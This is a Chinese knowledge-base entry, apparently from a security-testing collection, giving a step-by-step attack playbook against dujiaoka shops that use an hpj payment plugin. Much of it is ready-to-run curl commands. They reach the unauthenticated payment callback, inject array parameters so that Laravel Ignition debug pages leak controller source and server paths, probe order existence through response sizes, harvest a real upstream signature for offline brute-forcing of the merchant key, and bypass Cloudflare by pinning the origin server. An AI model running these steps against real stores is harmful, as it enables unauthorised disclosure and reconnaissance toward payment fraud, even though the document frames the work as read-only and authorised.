# 独角数卡 dujiaoka hpj 自建支付通道：回调零凭据可达 + Ignition 源码回显 + 订单存在性 oracle

> 姊妹条目
> - kb#27789：同站同产品，生产 APP_DEBUG=true 的**另一条**触发路径（查单接口传空 order_sn 抛 TypeError）
> - kb#27817 / kb#27902：同站 /search-order-by-email、/detail-order-sn 的零鉴权读单读码（真正的取码面）
> 本条只负责：**POST 回调路由真伪判定 + 数组参数打穿 stripslashes 的源码回显 + 三态订单 oracle**。

## 0. 适用面与前置

- 产品形态：dujiaoka 独角数卡 2.0.5（Laravel 6.x / PHP 7.4）二次开发站，接了自建第三方支付插件（本文 hpj 系）。
- 路由形态：
  - 扫码支付页 `/pay/{handle}/{handle}/{order_sn}`，handle 实测 `hpjalipay` / `hpjwxpay`
  - 回调 `/pay/{ch}/notify_url`（POST）
  - 四段形 `/pay/{ch}/notify/{order_sn}`（GET-only，POST 必 405）
- 硬前提：生产 `APP_DEBUG=true` 且 `facade/ignition` 在线（否则只有 <5KB 通用 500 页）。
- 凭据要求：**零账号、零 Cookie、零 Authorization**。只需要一个自控邮箱 + 一个有库存的商品来建一张自建未付单。
- 通道铁律：`curl -sk --noproxy '*'` 直连源站。走 CDN/代理会改写响应；**Cloudflare 前置站会直接把 POST notify_url 403 掉（~5657B HTML）**，这正是「dujiaoka 回调打不通」的最常见假阴性来源。
- 节奏：串行 ≥3s；全程只读，只建自建测试单，不付款。

## 1. 判定顺序（先证明路由存在，再谈泄露，最后才谈 oracle）

### 1.1 产品指纹 + 调试组件在线

```bash
H='https://<HOST>'
curl -sS -k --noproxy '*' -D - -o /dev/null "$H/order-search"
#   200 且含 search-order-by-email / search-order-by-browser 两个 form action ⇒ dujiaoka
curl -sS -k --noproxy '*' -D - "$H/_ignition/health-check"
#   200 ⇒ APP_DEBUG=true 且 Ignition 组件在线（不 200 就别指望后面有源码回显）
```

### 1.2 建一张自建未付单（_token / gid / payway 全部现取）

```bash
curl -sS -k --noproxy '*' -c ck.txt "$H/buy/<GID>" -o buy.html
TOK=$(grep -oE 'name="_token" value="[^"]+"' buy.html | head -1 | sed 's/.*value="//;s/"//')
curl -sS -k --noproxy '*' -b ck.txt -c ck.txt -D - -o /dev/null -X POST "$H/create-order" \
  --data-urlencode "_token=$TOK" --data-urlencode "gid=<GID>" \
  --data-urlencode "email=<自控邮箱>" --data-urlencode "payway=<hpj通道序号>" \
  --data-urlencode "by_amount=1" --data-urlencode "aff="
#   期望 302 → Location: $H/bill/<ORDER_SN>（16 位大写字母数字）
```

建单面本身通常零人机校验（无 Turnstile / captcha 字面量）。有它就够做后面所有对照。

### 1.3 主判据 A：POST 回调路由真实可达

```bash
curl -sS -k --noproxy '*' -X POST "$H/pay/hpjalipay/notify_url" -D - ; echo
#   200 / 4 bytes / body「fail」  ⇒ 路由真实存在，进到了 PHP 控制器（不是网关层）
```

三态分辨「为什么不可达」：

| 现象 | 含义 |
|---|---|
| 200 + 4B `fail` | 回调真实可达 ✅ |
| 403 + ~5657B HTML | Cloudflare / CDN 前置挡死（换源站或姊妹域） |
| 404 + ~548B | nginx 层无此路径（插件没装或路由改名） |

同一模板的另一通道 `/pay/hpjwxpay/notify_url` 行为一致（共用 `notifyUrl()` 逻辑），可交叉验证。

### 1.4 主判据 B：数组参数打穿 stripslashes → Ignition 回显控制器源码

```bash
curl -sS -k --noproxy '*' -o n500.html -X POST "$H/pay/hpjalipay/notify_url" \
  --data 'trade_order_id[]=x&hash[]=y&status[]=OD'
grep -oE '<title>[^<]*</title>|HpjalipayController\.php|application_path[^,]*|framework_version[^,]*|php_version[^,]*' n500.html | head
```

期望：`500` / 数十万字节 / title `🧨 stripslashes() expects parameter 1 to be string, array given`。

回显的关键源码（notifyUrl，实测行号）：

```
 96  public function notifyUrl(Request $request)
 97  {
 98      $data = $request->post();
 99      foreach ($data as $k => $v) {
100          $data[$k] = stripslashes($v);            // ← array 入参在此爆 TypeError
101      }
102      if (!isset($data['hash']) || !isset($data['trade_order_id'])) {
103          return 'fail';                            // ← 4B 基线
104      }
105      $order = $this->orderService->detailOrderSN($data['trade_order_id']);
106      if (!$order) {
107          return 'order error';                     // ← 11B
108      }
109      $payGateway = $this->payService->detail($order->pay_id);
110      if (!$payGateway) {
111          return 'fail';
112      }
113      //APP SECRET
114      $appkey = $payGateway->merchant_pem;          // ← 验签密钥来源
115      $hash = $this->generate_xh_hash($data, $appkey);   // ← 10B 'hash error' 在这之后
```

同一次响应还会带：20+ 文件绝对路径（`app/Http/Middleware/PayGateWay.php`、`app/Common/DujiaoSystem.php`、`vendor/laravel/...`）、`framework_version`、`php_version`、`application_path`、git commit message。

> 判读：这一段同时说明了 **验签在查单之后**，这就是下面 oracle 的成因。

### 1.5 订单存在性 oracle（三态，只看字节数 + 文案）

```bash
# ① 4B：缺 hash / trade_order_id
curl -sS -k --noproxy '*' -X POST "$H/pay/hpjalipay/notify_url" --data ''
# ② 11B：字段齐全但单号不存在
curl -sS -k --noproxy '*' -X POST "$H/pay/hpjalipay/notify_url" --data \
 'trade_order_id=ZZZZZZZZZZZZZZZZ&appid=00000000000&total_fee=39.90&status=OD&plugins=wxpay&time=<ts>&nonce_str=abcdef123456&hash=00000000000000000000000000000000'
# ③ 10B：单号存在，死在验签
curl -sS -k --noproxy '*' -X POST "$H/pay/hpjalipay/notify_url" --data \
 'trade_order_id=<真SN>&appid=00000000000&total_fee=39.90&status=OD&plugins=wxpay&time=<ts>&nonce_str=abcdef123456&hash=00000000000000000000000000000000'
```

| 输入 | HTTP | 字节 | body | 结论 |
|---|---|---|---|---|
| 空体 / 缺关键字段 | 200 | 4 | `fail` | 基线 |
| 单号不存在 | 200 | 11 | `order error` | **ABSENT** |
| 单号存在 | 200 | 10 | `hash error` | **EXIST**（已越过 105 行查单、到达 115 行验签） |

注意区分：`order error`(11B) 与 `hash error`(10B) 只差 1 字节，务必按 body 文案判，不要只看长度。

**局限（别过度吹）**：`order_sn` 是 16 位大写字母数字，不可枚举。这个 oracle 只能对「已有候选 sn」验存在，候选来源是 `/bill`、`/detail-order-sn`、邮件通知、Wayback 存档等，不是爆破面。

### 1.6 阴性校验：零密钥伪造必须被拒，且状态不得翻转

```bash
curl -sS -k --noproxy '*' "$H/check-order-status/<ORDER_SN>"
#   期望仍 {"msg":"wait....","code":400000}（逐字节与打之前一致）
curl -sS -k --noproxy '*' "$H/detail-order-sn/<ORDER_SN>" -o d.html
#   <textarea id="couponCode"> 内容长度仍为 0 / orderinfo-kami=0
```

若无泄露的 `merchant_pem`，任何伪造都只会得到 `hash error`，订单状态不动 ⇒ 本条止步于信息泄露 + oracle，**不构成伪造支付**。

### 1.7 附带：支付页零鉴权 + 上游收单商户身份泄露

```bash
curl -sS -k --noproxy '*' "$H/pay-gateway/pay%252Fhpjwxpay/hpjwxpay/<SN>" -D - -o /dev/null   # 302 → /pay/hpjwxpay/hpjwxpay/<SN>（注意 %252F）
curl -sS -k --noproxy '*' "$H/pay/hpjwxpay/hpjwxpay/<SN>" -o pay.html
grep -oE 'https://go\.xunhuweb\.com/[^"&<]*\?[^"<]*' pay.html | head -1
#   → …/payments/wechat/qrcode_v3?id=…&nonce_str=…&time=…&appid=<商户号>&hash=<真实签名>
```

拿到真实签名样本后可以做「密钥是否为空/弱值」的离线反证（枚举排序方式 × URL 编码 × 大写 × 空 key/站名类 key × md5/sha1/sha256）。实测穷举 3840 种变体零命中 ⇒ `merchant_pem` 非空、非站名类弱值。

## 2. 判读总表

| 观察 | 结论 |
|---|---|
| 200/4B `fail` | POST 回调真实可达（核心前提） |
| 500 />500KB + `HpjalipayController.php` 行号 | 源码泄露成立（主结论） |
| 405 + `allow: POST` + Symfony `MethodNotAllowedHttpException` | 路由确已注册，且 APP_DEBUG=true |
| `order error` 与 `hash error` 可区分 | 订单存在性 oracle 成立 |
| 验签通过且 `/check-order-status` 翻转 | 升级为伪造支付（需泄露 merchant_pem，本条未达） |
| 200 干净业务页 / 404 / CF 403 | 通道未启用、路由改名或被 CDN 挡死，本条不成立 |

## 3. 常见失败原因（按踩坑频率排序）

1. **把 CF 403 当成「回调不可达」**：403 + ~5657B HTML 是 CDN 层；必须找无 CF 前置的源站/姊妹域，或 `--resolve` 钉源站。
2. **handle 只解一次编码**：`/pay-gateway/pay%2F...` 会 404，必须写 `%252F`。
3. **传单值参数**：只有「字符串位置收到 array」（`trade_order_id[]=x`）才触发 `stripslashes()` TypeError；`trade_order_id=x` 不会。
4. **APP_DEBUG=false**：只有 <5KB 通用 500 页；先打 `/_ignition/health-check` 判断是否值得继续。
5. **只想一步伪造回调**：密钥在服务端 `merchant_pem`，没有泄露值必然 `hash error`，反复重试无意义。
6. **把 10B/11B 搞反**：`hash error`=10B（单存在），`order error`=11B（单不存在），只差一字节。

## 4. 纪律

只建自建测试单、只用自己的邮箱、绝不付款、绝不对真实买家订单做写操作；`hash` 一律填 32 个 0 表示「零密钥」。若目标是客户生产站，先确认授权范围。